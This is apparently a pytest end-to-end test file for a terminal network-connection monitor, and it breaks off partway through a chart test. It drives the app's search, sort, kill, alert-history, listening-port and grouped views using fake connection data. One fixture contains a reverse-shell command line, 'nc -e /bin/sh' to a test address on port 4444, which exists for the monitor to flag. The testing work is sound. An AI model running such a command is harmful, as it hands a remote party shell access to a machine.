"""End-to-end tests of the Textual app with a simulated terminal"""
import asyncio

import pytest

pytest.importorskip("textual")

from wtfcalls.chart import RANGES
from wtfcalls.filters import ConnectionFilter
from helpers import FakeCollector, FakeResolver, FakeTraffic
from wtfcalls.security import SecurityMonitor
from wtfcalls.tracker import ConnectionTracker
from wtfcalls.tui import (SORT_COLUMNS, ChartScreen, ConnectionTable, SearchModal, SortModal,
                          WTFCallsApp, address_widths, fit, format_bytes)

RANGE_LABELS = [label for label, _ in RANGES]

FIREFOX = dict(pid=10, name="firefox", lp=50001, rip="93.184.216.34", rp=443)
SSH = dict(pid=20, name="ssh", lp=50002, rip="10.0.0.7", rp=22)
NC = dict(pid=30, name="nc", lp=50003, rip="203.0.113.9", rp=4444)
# Markup-like text everywhere a user or the network could put it
EVIL = dict(pid=40, name="[bold]x[/nope]", lp=50004, rip="198.51.100.1", rp=8000)


def make_app(specs, size=(140, 30), **config):
    collector = FakeCollector(specs)
    traffic = FakeTraffic()
    config = {"delay_new": 10, "delay_closed": 10, "poll_interval": 0.1, **config}
    tracker = ConnectionTracker(config, collector=collector, traffic_monitor=traffic,
                                security_monitor=SecurityMonitor(quiet=True))
    resolver = FakeResolver({"93.184.216.34": "example.com"})
    app = WTFCallsApp(config, tracker=tracker, conn_filter=ConnectionFilter.from_config(config),
                      dns_resolver=resolver)
    return app, collector, traffic


def run(coro):
    asyncio.run(coro)


def table_rows(app):
    table = app.connection_table
    return [[str(cell) for cell in table.get_row_at(i)] for i in range(table.row_count)]


def column(app, name):
    index = [c for c in ("pid", "program", "local", "lport", "remote", "rport", "dir",
                         "security", "in", "out", "status")].index(name)
    return [row[index] for row in table_rows(app)]


async def settle(pilot, polls=2):
    for _ in range(polls):
        await pilot.app.refresh_data()
    await pilot.pause()


async def pick_sort(pilot, column_key, flip=False):
    """Open the sort dialog, move to the column, optionally switch its direction, apply"""
    app = pilot.app
    await pilot.press("s")
    await pilot.pause()
    assert isinstance(app.screen, SortModal)
    keys = [key for key, _, _ in SORT_COLUMNS]
    current = keys.index(app.screen.selection()[0])
    steps = keys.index(column_key) - current
    if steps:
        await pilot.press(*(["down" if steps > 0 else "up"] * abs(steps)))
    if flip:
        await pilot.press("right")
    # Space selects the column and keeps the dialog open, Enter applies
    await pilot.press("space")
    await pilot.pause()
    assert isinstance(app.screen, SortModal) and app.screen.current == column_key
    await pilot.press("enter")
    await pilot.pause()
    assert not isinstance(app.screen, SortModal)


def test_helpers():
    assert fit("abcdef", 4) == "abc…" and fit("abc", 4) == "abc" and fit("abc", 1) == "a"
    assert [format_bytes(v) for v in (0, 1023, 1024, 1536, 5 * 1024**2, 3 * 1024**3)] == \
        ["0B", "1023B", "1.0K", "1.5K", "5.0M", "3.0G"]
    assert address_widths(80) == (15, 15)
    assert address_widths(400) == (39, 60)
    local, remote = address_widths(140)
    assert 15 <= local <= 39 and 15 <= remote <= 60


def test_rows_columns_and_status():
    async def scenario():
        app, collector, traffic = make_app([FIREFOX, SSH, NC, EVIL])
        traffic.counters[("192.168.1.10", 50001, "93.184.216.34", 443)] = (2048, 5 * 1024 * 1024)
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            assert column(app, "program") == ["[bold]x[/nope]", "firefox", "nc", "ssh"]
            assert column(app, "status") == ["ACTIVE"] * 4          # baseline is not NEW
            assert column(app, "remote")[1] == "example.com"         # resolved hostname
            assert column(app, "security") == ["Normal", "Normal", "! Suspicious", "Normal"]
            # measured traffic is shown, unmeasured is "-" and never a made-up number
            assert column(app, "in") == ["-", "5.0M", "-", "-"]
            assert column(app, "out") == ["-", "2.0K", "-", "-"]
            assert app.status_display.text.startswith("Active: 4 | New: 0 | Closed: 0 | Suspicious: 1")

            # The security verdict must stay put on every following poll
            for _ in range(5):
                await settle(pilot, 1)
                assert column(app, "security")[2] == "! Suspicious"

            collector.specs = [FIREFOX, NC, dict(pid=50, name="curl", lp=50005, rp=80)]
            await settle(pilot, 1)
            assert list(zip(column(app, "program"), column(app, "status"))) == [
                ("curl", "NEW"), ("firefox", "ACTIVE"), ("nc", "ACTIVE"),
                ("[bold]x[/nope]", "CLOSED"), ("ssh", "CLOSED")]
            assert "New: 1 | Closed: 2" in app.status_display.text
    run(scenario())


def test_search_modal_flow():
    async def scenario():
        app, _, _ = make_app([FIREFOX, SSH, NC])
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            await pilot.press("/")
            await pilot.pause()
            assert isinstance(app.screen, SearchModal)

            await pilot.press("s", "u", "s")
            await pilot.pause()
            modal = app.screen
            assert modal.suggestions[0][0] == "suspicious"
            await pilot.press("tab")
            await pilot.pause()
            assert modal.query_one("#search_input").value == "suspicious"
            await pilot.press("enter")
            await pilot.pause()
            assert not isinstance(app.screen, SearchModal)
            assert app.current_search_filter == "suspicious"
            assert column(app, "program") == ["nc"]
            assert "Search: suspicious" in app.status_display.text

            # Escape cancels and keeps the filter (and does not quit the app)
            await pilot.press("/")
            await pilot.pause()
            await pilot.press("x", "escape")
            await pilot.pause()
            assert app.is_running and not isinstance(app.screen, SearchModal)
            assert app.current_search_filter == "suspicious"

            # Submitting an empty query clears it; arrow keys do not crash on an empty list
            await pilot.press("/")
            await pilot.pause()
            for _ in range(len("suspicious")):
                await pilot.press("backspace")
            await pilot.press("z", "z", "z", "down", "up", "tab", "backspace", "backspace", "backspace", "enter")
            await pilot.pause()
            assert app.current_search_filter == ""
            assert len(table_rows(app)) == 3

            # Markup characters in a query must not break rendering
            await pilot.press("/")
            await pilot.pause()
            await pilot.press(*"[/red] [::1]", "enter")
            await pilot.pause()
            assert app.current_search_filter == "[/red] [::1]"
            assert table_rows(app) == []
            await pilot.press("ctrl+l")
            await pilot.pause()
            assert app.current_search_filter == "" and len(table_rows(app)) == 3

            # Multi-term search with completion of the last term
            await pilot.press("/")
            await pilot.pause()
            await pilot.press(*"ssh out", "tab", "enter")
            await pilot.pause()
            assert app.current_search_filter == "ssh outbound"
            assert column(app, "program") == ["ssh"]
    run(scenario())


def test_freeze_refresh_reset():
    async def scenario():
        app, collector, _ = make_app([FIREFOX, SSH])
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            await pilot.press("space")
            await pilot.pause()
            assert app.frozen and "FROZEN at" in app.status_display.text
            assert app.status_display.has_class("frozen")

            collector.specs = [FIREFOX, SSH, NC]
            await settle(pilot, 3)
            assert column(app, "program") == ["firefox", "ssh"]      # nothing changes while frozen

            await pilot.press("space")
            await settle(pilot, 1)
            assert not app.frozen and "nc" in column(app, "program")
            assert not app.status_display.has_class("frozen")

            # r while frozen unfreezes and shows a temporary note
            await pilot.press("space")
            await pilot.pause()
            await pilot.press("r")
            await pilot.pause()
            assert not app.frozen and "refreshed" in app.status_display.text

            # R: everything forgotten, current connections are the new baseline
            app.current_search_filter = "nc"
            await pilot.press("R")
            await pilot.pause()
            assert app.current_search_filter == ""
            assert column(app, "status") == ["ACTIVE"] * 3
            assert "reset complete" in app.status_display.text
    run(scenario())


def test_poll_errors_do_not_crash():
    async def scenario():
        app, collector, _ = make_app([FIREFOX])
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            collector.error = PermissionError("no access")
            await settle(pilot, 2)
            assert app.is_running
            assert "Error: PermissionError: no access" in app.status_display.text
            assert column(app, "program") == ["firefox"]             # last good data stays
            collector.error = None
            await settle(pilot, 1)
            assert "Error" not in app.status_display.text
    run(scenario())


def test_cursor_and_scroll_survive_updates():
    async def scenario():
        specs = [dict(pid=100 + i, name=f"proc{i:03d}", lp=40000 + i, rp=443) for i in range(100)]
        app, collector, traffic = make_app(specs)
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            table = app.connection_table
            await pilot.press(*["pagedown"] * 3)
            await pilot.pause()
            row, scroll = table.cursor_row, table.scroll_y
            assert row > 20 and scroll > 0
            program = column(app, "program")[row]

            # Cell-only change: nothing moves
            traffic.counters[("192.168.1.10", 40000, "93.184.216.34", 443)] = (1, 1)
            await settle(pilot, 1)
            assert (table.cursor_row, table.scroll_y) == (row, scroll)

            # Rows appear above and one disappears: cursor follows its row, view stays
            collector.specs = ([dict(pid=1, name="aaa-new", lp=30000, rp=443)] +
                               [s for s in specs if s["name"] != "proc005"])
            await settle(pilot, 1)
            await pilot.pause()
            assert column(app, "program")[table.cursor_row] == program
            assert abs(table.scroll_y - scroll) <= 2

            # The row under the cursor closes and later disappears: cursor stays in range
            collector.specs = [s for s in collector.specs if s["name"] != program]
            await settle(pilot, 1)
            assert column(app, "program")[table.cursor_row] == program    # shown as CLOSED
            collector.specs = collector.specs[:3]
            await settle(pilot, 1)
            assert 0 <= table.cursor_row < table.row_count
    run(scenario())


def test_resize_and_quit():
    async def scenario():
        app, _, _ = make_app([FIREFOX, SSH], debug=True)
        async with app.run_test(size=(200, 30)) as pilot:
            await settle(pilot)
            wide = app.connection_table._widths
            if not hasattr(pilot, "resize_terminal"):   # older Textual
                await pilot.press("q")
                return
            await pilot.resize_terminal(90, 20)
            await pilot.pause()
            assert app.connection_table._widths != wide
            assert column(app, "program") == ["firefox", "ssh"]
            await pilot.resize_terminal(20, 5)
            await pilot.pause()
            assert app.is_running
            await pilot.press("q")
            await pilot.pause()
        assert app.dns_resolver.closed and app.return_code in (0, None)
    run(scenario())


def test_cli_filter_applies_in_tui():
    async def scenario():
        app, _, _ = make_app([FIREFOX, SSH, NC], filter_alert=["suspicious"])
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            assert column(app, "program") == ["nc"]
    run(scenario())


def test_detail_dialog_sort_rates_export(tmp_path):
    from wtfcalls.tui import DetailModal

    async def scenario():
        app, collector, traffic = make_app([FIREFOX, SSH, NC])
        ssh_socket = ("192.168.1.10", 50002, "10.0.0.7", 22)
        traffic.counters[ssh_socket] = (1000, 9000)
        traffic.counters[("192.168.1.10", 50001, "93.184.216.34", 443)] = (500, 100)
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)

            # Enter on the suspicious row explains the verdict
            await pilot.press("down", "enter")
            await pilot.pause()
            assert isinstance(app.screen, DetailModal)
            text = app.screen.details().plain
            assert "nc (PID 30)" in text and "203.0.113.9 port 4444" in text
            assert "Suspicious port (level 1): Connection to potentially suspicious port" in text
            assert "no byte counters" in text
            await pilot.press("/")            # other dialogs do not stack on top
            await pilot.pause()
            assert isinstance(app.screen, DetailModal)
            await pilot.press("escape")
            await pilot.pause()
            assert app.is_running and not isinstance(app.screen, DetailModal)

            # s opens the sort dialog: Space picks a column, left/right switches the direction
            assert column(app, "program") == ["firefox", "nc", "ssh"]
            await pick_sort(pilot, "in")
            assert "Sort: In ▼" in app.status_display.text
            assert column(app, "program") == ["ssh", "firefox", "nc"]      # 9000, 100, unmeasured
            await pick_sort(pilot, "in", flip=True)
            assert "Sort: In ▲" in app.status_display.text
            assert column(app, "program") == ["firefox", "ssh", "nc"]      # unmeasured stays last
            await pick_sort(pilot, "out")
            assert column(app, "program") == ["ssh", "firefox", "nc"]      # 1000, 500, unmeasured
            await pick_sort(pilot, "rport")
            assert column(app, "rport") == ["22", "443", "4444"]
            await pick_sort(pilot, "rport", flip=True)
            assert column(app, "rport") == ["4444", "443", "22"]
            await pick_sort(pilot, "remote")
            assert column(app, "remote") == ["10.0.0.7", "203.0.113.9", "example.com"]
            await pick_sort(pilot, "security")
            assert column(app, "program")[0] == "nc"                       # worst first
            await pick_sort(pilot, "status", flip=True)
            assert "Sort: Status ▼" in app.status_display.text

            # Esc keeps the current order, the dialog starts on the current column
            await pilot.press("s")
            await pilot.pause()
            assert isinstance(app.screen, SortModal)
            assert app.screen.selection() == ("status", True)
            await pilot.press("down", "escape")
            await pilot.pause()
            assert (app.sort_column, app.sort_desc) == ("status", True)
            # Moving alone selects nothing: Enter without Space keeps the column
            await pilot.press("s", "down", "down", "enter")
            await pilot.pause()
            assert not isinstance(app.screen, SortModal)
            assert (app.sort_column, app.sort_desc) == ("status", True)
            await pick_sort(pilot, "status", flip=True)
            assert "Sort:" not in app.status_display.text

            # t switches the traffic columns to bytes/second
            await pilot.press("t")
            await pilot.pause()
            labels = [str(c.label) for c in app.connection_table.columns.values()]
            assert "In/s" in labels and "Out/s" in labels
            assert column(app, "in") == ["0B", "-", "0B"]
            await pilot.press("t")
            await pilot.pause()
            assert column(app, "in") == ["100B", "-", "8.8K"]

            # e exports what is shown
            app.current_search_filter = "ssh"
            app.update_display()
            await pilot.press("e")
            await pilot.pause()
            assert "Exported 1 connections to" in app.status_display.text
            import glob
            import json
            files = glob.glob("wtfcalls-export-*.json")
            assert len(files) == 1
            assert [c["process_name"] for c in json.load(open(files[0]))] == ["ssh"]
    run(scenario())


def _spawn_sleeper():
    import subprocess
    import sys
    return subprocess.Popen([sys.executable, "-c", "import time; time.sleep(120)"])


def _wait_exit(proc, timeout=5):
    import subprocess
    try:
        return proc.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        return None


def test_kill_process_flow():
    import signal
    from wtfcalls.tui import KillModal

    async def scenario():
        victim, survivor = _spawn_sleeper(), _spawn_sleeper()
        try:
            specs = [dict(pid=victim.pid, name="aaa-victim", lp=50001, rp=443),
                     dict(pid=victim.pid, name="aaa-victim", lp=50002, rp=443),
                     dict(pid=survivor.pid, name="bbb-survivor", lp=50003, rp=443),
                     dict(pid=0, name="<Unknown>", lp=50004, rp=443)]
            app, _, _ = make_app(specs)
            async with app.run_test(size=(140, 30)) as pilot:
                await settle(pilot)

                # Row without a known PID: explained, no dialog
                await pilot.press("k")
                await pilot.pause()
                assert not isinstance(app.screen, KillModal)
                assert "owning process is unknown" in app.status_display.text

                # Cancel paths send nothing
                await pilot.press("down", "k")
                await pilot.pause()
                assert isinstance(app.screen, KillModal)
                assert "2 shown for this process" in app.screen.message().plain
                await pilot.press("k", "enter", "x", "n")   # stray keys must not confirm
                await pilot.pause()
                assert not isinstance(app.screen, KillModal)
                await pilot.press("k", "escape")
                await pilot.pause()
                assert app.is_running and victim.poll() is None

                # y = SIGTERM
                await pilot.press("k", "y")
                await pilot.pause()
                assert _wait_exit(victim) == -signal.SIGTERM
                assert f"Sent SIGTERM to" in app.status_display.text
                assert survivor.poll() is None

                # Process already gone: reported, nothing else touched
                await pilot.press("k")
                await pilot.pause()
                assert not isinstance(app.screen, KillModal)
                assert "no longer exists" in app.status_display.text

                # K = SIGKILL
                await pilot.press("down", "down", "k")
                await pilot.pause()
                assert isinstance(app.screen, KillModal)
                await pilot.press("K")
                await pilot.pause()
                assert _wait_exit(survivor) == -signal.SIGKILL

                # Disabled mode (demo)
                app.allow_kill = False
                await pilot.press("k")
                await pilot.pause()
                assert "disabled" in app.status_display.text
        finally:
            for proc in (victim, survivor):
                if proc.poll() is None:
                    proc.kill()
                proc.wait()
    run(scenario())


def test_keyboard_navigation_over_many_pages():
    async def scenario():
        specs = [dict(pid=100 + i, name=f"proc{i:03d}", lp=40000 + i, rp=443) for i in range(100)]
        app, _, _ = make_app(specs)
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            table = app.connection_table
            visible = table.size.height - 1          # minus header

            def cursor_visible():
                return table.scroll_y <= table.cursor_row < table.scroll_y + visible

            assert table.cursor_row == 0
            await pilot.press("pagedown")
            await pilot.pause()
            assert table.cursor_row == 10
            await pilot.press("pagedown", "pagedown", "pagedown")
            await pilot.pause()
            assert table.cursor_row == 40 and table.scroll_y > 0 and cursor_visible()
            await pilot.press("pageup")
            await pilot.pause()
            assert table.cursor_row == 30 and cursor_visible()

            await pilot.press("end")
            await pilot.pause()
            assert table.cursor_row == 99 and cursor_visible()
            assert column(app, "program")[table.cursor_row] == "proc099"
            await pilot.press("pagedown", "down")           # already at the end: stays
            await pilot.pause()
            assert table.cursor_row == 99

            await pilot.press("home")
            await pilot.pause()
            assert table.cursor_row == 0 and table.scroll_y == 0
            await pilot.press("pageup", "up")
            await pilot.pause()
            assert table.cursor_row == 0

            # Line by line all the way to the bottom: the view follows the cursor
            for step in range(1, 100):
                await pilot.press("down")
                if step % 20 == 0:
                    await pilot.pause()
                    assert table.cursor_row == step and cursor_visible()
            await pilot.pause()
            assert table.cursor_row == 99 and cursor_visible()

            # The position survives the periodic refresh
            await settle(pilot, 2)
            assert table.cursor_row == 99 and cursor_visible()
    run(scenario())


def test_alert_history_screen():
    from wtfcalls.tui import AlertsScreen, TextModal

    def inspector(pid):
        return {'user': 'alice', 'exe': '/usr/bin/nc', 'cmdline': 'nc -e /bin/sh 203.0.113.9 4444',
                'cwd': '/tmp', 'started': 1700000000.0, 'parent_pid': 4242, 'parent_name': 'bash'}

    async def scenario():
        app, collector, traffic = make_app([FIREFOX, NC])
        app.tracker.security_monitor.process_inspector = inspector
        app.tracker.security_monitor.threat_intel.known_malicious_ips.add("198.51.100.99")
        traffic.counters[("192.168.1.10", 50003, "203.0.113.9", 4444)] = (2048, 512)

        def alert_rows():
            table = app.screen.query_one("#alerts_table")
            return [[str(c) for c in table.get_row_at(i)] for i in range(table.row_count)]

        async with app.run_test(size=(160, 40)) as pilot:
            # Empty history
            app.tracker.security_monitor.alert_history.clear()
            app.tracker.security_monitor._open_alerts.clear()
            collector.specs = [FIREFOX]
            await settle(pilot)
            assert "Alerts:" not in app.status_display.text
            await pilot.press("a")
            await pilot.pause()
            assert isinstance(app.screen, AlertsScreen)
            assert "none so far" in app.screen.title_text
            await pilot.press("enter", "escape")
            await pilot.pause()
            assert app.is_running and not isinstance(app.screen, AlertsScreen)

            # A suspicious and a malicious connection appear
            collector.specs = [FIREFOX, NC,
                               dict(pid=77, name="backup-agent", lp=50009, rip="198.51.100.99", rp=8443)]
            await settle(pilot)
            assert "Alerts: 2" in app.status_display.text

            await pilot.press("a")
            await pilot.pause()
            rows = alert_rows()
            assert sorted(r[1] for r in rows) == ["Malicious", "Suspicious"]
            nc_row = next(r for r in rows if r[2] == "nc")
            assert nc_row[3] == "30" and nc_row[4] == "203.0.113.9:4444"
            assert nc_row[5] == "Suspicious port" and nc_row[7] == "active"

            # Full context of one alert
            await pilot.press(*(["down"] * rows.index(nc_row)), "enter")
            await pilot.pause()
            assert isinstance(app.screen, TextModal)
            text = app.screen.text.plain
            for expected in ("Suspicious (threat level 1)", "active: connection is still open",
                             "Suspicious port: Connection to potentially suspicious port (level 1)",
                             "nc (PID 30)", "alice", "/usr/bin/nc", "nc -e /bin/sh 203.0.113.9 4444",
                             "/tmp", "bash (PID 4242)", "TCP", "outbound",
                             "192.168.1.10 port 50003", "203.0.113.9 port 4444",
                             "Received    512B", "Sent        2.0K"):
                assert expected in text, expected
            await pilot.press("escape")
            await pilot.pause()
            assert isinstance(app.screen, AlertsScreen)

            # The connection closes: the alert stays in the history, marked closed.
            # The open screen refreshes by itself.
            collector.specs = [FIREFOX]
            await settle(pilot)
            app.screen.refresh_alerts()
            await pilot.pause()
            rows = alert_rows()
            assert len(rows) == 2 and {r[7] for r in rows} == {"closed"}
            assert "2 total, 0 active" in app.screen.title_text

            # The same connection again is a new alert, not a duplicate of the open one
            collector.specs = [FIREFOX, NC]
            await settle(pilot, 3)
            app.screen.refresh_alerts()
            await pilot.pause()
            rows = alert_rows()
            assert len(rows) == 3 and [r[7] for r in rows].count("active") == 1
            assert rows[0][2] == "nc" and rows[0][7] == "active"       # newest first

            await pilot.press("a")                                     # a closes again
            await pilot.pause()
            assert not isinstance(app.screen, AlertsScreen)
            assert "Alerts: 3" in app.status_display.text
    run(scenario())


def test_listening_ports_screen():
    from wtfcalls.tui import ListeningScreen

    async def scenario():
        app, collector, _ = make_app([FIREFOX, dict(pid=5, name="sshd", lp=22, rip="192.168.1.50",
                                                    rp=61000, direction="in")])
        collector.last_listening = [
            {'pid': 7, 'name': 'cupsd', 'proto': 'tcp', 'ip': '127.0.0.1', 'port': 631},
            {'pid': 5, 'name': 'sshd', 'proto': 'tcp', 'ip': '*', 'port': 22},
            {'pid': 0, 'name': '<Unknown>', 'proto': 'udp', 'ip': '*', 'port': 68},
        ]
        async with app.run_test(size=(160, 30)) as pilot:
            await settle(pilot)
            await pilot.press("l")
            await pilot.pause()
            assert isinstance(app.screen, ListeningScreen)
            table = app.screen.query_one("#listen_table")
            rows = [[str(c) for c in table.get_row_at(i)] for i in range(table.row_count)]
            assert rows == [
                ["TCP", "* (any)", "22", "5", "sshd", "all interfaces", "1"],
                ["UDP", "* (any)", "68", "-", "<Unknown>", "all interfaces", "-"],
                ["TCP", "127.0.0.1", "631", "7", "cupsd", "this machine only", "-"],
            ]
            assert "3 sockets, 2 reachable on all interfaces" in \
                app.screen.title_text

            # Live: a listener goes away
            collector.last_listening = collector.last_listening[:2]
            await settle(pilot, 1)
            app.screen.refresh_listening()
            await pilot.pause()
            assert table.row_count == 2

            await pilot.press("enter", "k", "a", "/")      # no other dialog on top, nothing killed
            await pilot.pause()
            assert isinstance(app.screen, ListeningScreen)
            await pilot.press("escape")
            await pilot.pause()
            assert app.is_running and not isinstance(app.screen, ListeningScreen)
    run(scenario())


def test_open_files_screen(tmp_path):
    import os
    from wtfcalls.tui import OpenFilesScreen

    async def scenario():
        first = open(tmp_path / "evidence-one.log", "w")
        specs = [dict(pid=os.getpid(), name="aaa-me", lp=50001, rp=443),
                 dict(pid=0, name="<Unknown>", lp=50002, rp=443)]
        app, _, _ = make_app(specs)
        try:
            async with app.run_test(size=(160, 30)) as pilot:
                await settle(pilot)

                def paths():
                    table = app.screen.query_one("#files_table")
                    return [str(table.get_row_at(i)[2]) for i in range(table.row_count)]

                await pilot.press("o")                       # row without PID
                await pilot.pause()
                assert not isinstance(app.screen, OpenFilesScreen)
                assert "owning process is unknown" in app.status_display.text

                await pilot.press("down", "o")
                await pilot.pause()
                assert isinstance(app.screen, OpenFilesScreen)
                assert str(tmp_path / "evidence-one.log") in paths()
                title = app.screen.title_text
                assert f"(PID {os.getpid()})" in title and "r = reload" in title

                # r reloads the snapshot
                second = open(tmp_path / "evidence-two.log", "w")
                try:
                    assert str(tmp_path / "evidence-two.log") not in paths()
                    await pilot.press("r")
                    await pilot.pause()
                    assert str(tmp_path / "evidence-two.log") in paths()
                    assert paths() == sorted(paths())
                finally:
                    second.close()

                await pilot.press("k", "enter", "a")         # nothing else opens on top
                await pilot.pause()
                assert isinstance(app.screen, OpenFilesScreen)
                await pilot.press("escape")
                await pilot.pause()
                assert app.is_running and not isinstance(app.screen, OpenFilesScreen)

                # Listing our own files is fine, signalling ourselves is not
                await pilot.press("k")
                await pilot.pause()
                assert "Refusing to signal wtfcalls itself" in app.status_display.text

                app.allow_kill = False                       # demo mode
                await pilot.press("o")
                await pilot.pause()
                assert "Open files is disabled" in app.status_display.text
        finally:
            first.close()
    run(scenario())


def test_grouped_view():
    async def scenario():
        specs = [dict(pid=4194314, name="firefox", lp=50001, rip="93.184.216.34", rp=443),
                 dict(pid=4194314, name="firefox", lp=50002, rip="93.184.216.34", rp=443),
                 dict(pid=4194314, name="firefox", lp=50003, rip="10.0.0.9", rp=8000),
                 dict(pid=20, name="ssh", lp=50010, rip="10.0.0.7", rp=22),
                 dict(pid=30, name="nc", lp=50020, rip="203.0.113.9", rp=4444),
                 dict(pid=5, name="sshd", lp=22, rip="10.0.0.3", rp=61000, direction="in")]
        app, collector, traffic = make_app(specs)
        traffic.counters[("192.168.1.10", 50001, "93.184.216.34", 443)] = (100, 1000)
        traffic.counters[("192.168.1.10", 50002, "93.184.216.34", 443)] = (200, 2000)
        traffic.counters[("192.168.1.10", 50010, "10.0.0.7", 22)] = (5000, 50)
        async with app.run_test(size=(160, 30)) as pilot:
            await settle(pilot)
            await pilot.press("g")
            await pilot.pause()
            assert "Grouped: 4 processes" in app.status_display.text
            assert column(app, "program") == ["▸ firefox", "▸ nc", "▸ ssh", "▸ sshd"]
            firefox = table_rows(app)[0]
            assert firefox[0] == "4194314" and firefox[2] == "3 connections"
            assert firefox[4] == "2 hosts" and firefox[5] == "*"
            assert (firefox[8], firefox[9]) == ("2.9K", "300B")          # sums of measured sockets
            assert column(app, "remote")[2] == "10.0.0.7" and column(app, "rport")[2] == "22"
            assert column(app, "security") == ["Normal", "! Suspicious", "Normal", "Normal"]
            assert column(app, "dir") == ["→", "→", "→", "←"]
            assert column(app, "in")[1] == "-"                             # nc: nothing measured

            # Enter expands and collapses a process
            await pilot.press("enter")
            await pilot.pause()
            assert column(app, "program") == ["▾ firefox", "  firefox", "  firefox", "  firefox",
                                              "▸ nc", "▸ ssh", "▸ sshd"]
            assert column(app, "lport")[1:4] == ["50003", "50001", "50002"]

            # Enter on a member still opens its details
            from wtfcalls.tui import DetailModal, KillModal
            await pilot.press("down", "enter")
            await pilot.pause()
            assert isinstance(app.screen, DetailModal)
            await pilot.press("escape")
            await pilot.pause()

            # Sorting by traffic orders the processes by their totals
            await pick_sort(pilot, "out")
            assert [p for p in column(app, "program") if p[0] in "▸▾"] == \
                ["▸ ssh", "▾ firefox", "▸ nc", "▸ sshd"]
            await pick_sort(pilot, "status")

            # New connection inside a collapsed process shows on the summary row
            await pilot.press("home", "enter")                            # collapse firefox
            await pilot.pause()
            collector.specs = specs + [dict(pid=4194314, name="firefox", lp=50004, rip="10.0.0.9", rp=8000)]
            await settle(pilot, 1)
            assert column(app, "program")[0] == "▸ firefox"
            assert table_rows(app)[0][2] == "4 connections" and column(app, "status")[0] == "NEW"

            # A process that disappears completely leaves as CLOSED, then goes
            collector.specs = [s for s in collector.specs if s["name"] != "nc"]
            await settle(pilot, 1)
            assert ("▸ nc", "CLOSED") in list(zip(column(app, "program"), column(app, "status")))

            # Export still writes every connection, not the summary rows
            await pilot.press("e")
            await pilot.pause()
            assert "Exported 7 connections" in app.status_display.text

            # k on a summary row targets the process (here: a PID that does not exist)
            await pilot.press("k")
            await pilot.pause()
            assert not isinstance(app.screen, KillModal)
            assert "Process 4194314 no longer exists" in app.status_display.text

            # Search applies before grouping
            app.current_search_filter = "8000"
            app.update_display()
            await pilot.pause()
            assert column(app, "program") == ["▸ firefox"] and table_rows(app)[0][2] == "2 connections"

            await pilot.press("g")
            await pilot.pause()
            assert "Grouped" not in app.status_display.text
            assert column(app, "program") == ["firefox", "firefox"]
    run(scenario())


def test_close_single_connection_flow(monkeypatch):
    from wtfcalls import tui as wtfcalls_tui
    from wtfcalls.process_control import ProcessControlError
    from wtfcalls.tui import ConfirmModal

    async def scenario():
        closed = []
        outcome = {"error": None}

        def fake_close(conn):
            if outcome["error"]:
                raise ProcessControlError(outcome["error"])
            closed.append((conn.process_name, conn.lp))
        monkeypatch.setattr(wtfcalls_tui, "close_connection", fake_close)

        app, collector, _ = make_app([FIREFOX, SSH])
        async with app.run_test(size=(160, 30)) as pilot:
            await settle(pilot)

            # Cancel: nothing happens
            await pilot.press("x")
            await pilot.pause()
            assert isinstance(app.screen, ConfirmModal)
            assert "firefox (PID 10) keeps running" in app.screen.message.plain
            assert "example.com port 443" in app.screen.message.plain
            await pilot.press("x", "enter", "k", "n")
            await pilot.pause()
            await pilot.press("x", "escape")
            await pilot.pause()
            assert app.is_running and closed == []

            # Confirm
            await pilot.press("x", "y")
            await pilot.pause()
            assert closed == [("firefox", 50001)]
            assert "Closed firefox -> 93.184.216.34:443" in app.status_display.text

            # Failure is reported
            outcome["error"] = "Closing a single connection needs root (run wtfcalls with sudo)"
            await pilot.press("down", "x", "y")
            await pilot.pause()
            assert "needs root" in app.status_display.text and len(closed) == 1
            outcome["error"] = None

            # Already closed rows and summary rows are refused without asking
            collector.specs = [FIREFOX]
            await settle(pilot, 1)
            await pilot.press("end", "x")
            await pilot.pause()
            assert not isinstance(app.screen, ConfirmModal)
            assert "already closed" in app.status_display.text
            await pilot.press("g", "home", "x")
            await pilot.pause()
            assert not isinstance(app.screen, ConfirmModal)
            assert "Expand the process" in app.status_display.text

            app.allow_kill = False
            await pilot.press("x")
            await pilot.pause()
            assert "disabled" in app.status_display.text
    run(scenario())


def test_refresh_interval_keys():
    async def scenario():
        app, _, _ = make_app([FIREFOX], poll_interval=1.0)
        async with app.run_test(size=(140, 30)) as pilot:
            await settle(pilot)
            assert "Refresh:" not in app.status_display.text
            await pilot.press("+")
            await pilot.pause()
            assert app.refresh_interval == 0.5 and "Refresh: 0.5s" in app.status_display.text
            await pilot.press("+", "+", "+", "+")                # stops at the fastest step
            await pilot.pause()
            assert app.refresh_interval == 0.1
            await pilot.press("-", "-", "-")
            await pilot.pause()
            assert app.refresh_interval == 1.0
            # The new timer really polls
            polls = app.tracker.history.version
            await pilot.press("+", "+", "+")
            await pilot.pause(0.5)
            assert app.tracker.history.version > polls
    run(scenario())


def test_traffic_chart_screen():
    async def scenario():
        app, collector, traffic = make_app([FIREFOX, SSH])
        firefox_socket = ("192.168.1.10", 50001, "93.184.216.34", 443)
        ssh_socket = ("192.168.1.10", 50002, "10.0.0.7", 22)
        traffic.counters[firefox_socket] = (1000, 5000)
        traffic.counters[ssh_socket] = (100, 100)
        async with app.run_test(size=(120, 30)) as pilot:
            await settle(pilot)
            traffic.counters[firefox_socket] = (51000, 905000)
            traffic.counters[ssh_socket] = (2100, 100)
            await settle(pilot)

            await pilot.press("c")
            await pilot.pause(0.3)
            screen = app.screen
            assert isinstance(screen, ChartScreen) and screen.key is None
            assert RANGE_LABELS[screen.range_index] == "5m" and screen.mode == "both"
            drawing = screen.query_one("#chart_area").render()
            drawing = getattr(drawing, "plain", None) or str(drawing)
            assert any(0x2800 < ord(ch) <= 0x28ff for ch in drawing)       # bars were drawn
            legend = screen.legend().plain
            assert "▲ In" in legend and "▼ Out" in legend and "total 878.9K" in legend   # 900000 B in

            # m / i / o / b switch what is shown
            await pilot.press("m")
            await pilot.pause()
            assert screen.mode == "in" and "▼ Out" not in screen.legend().plain
            await pilot.press("o")
            await pilot.pause()
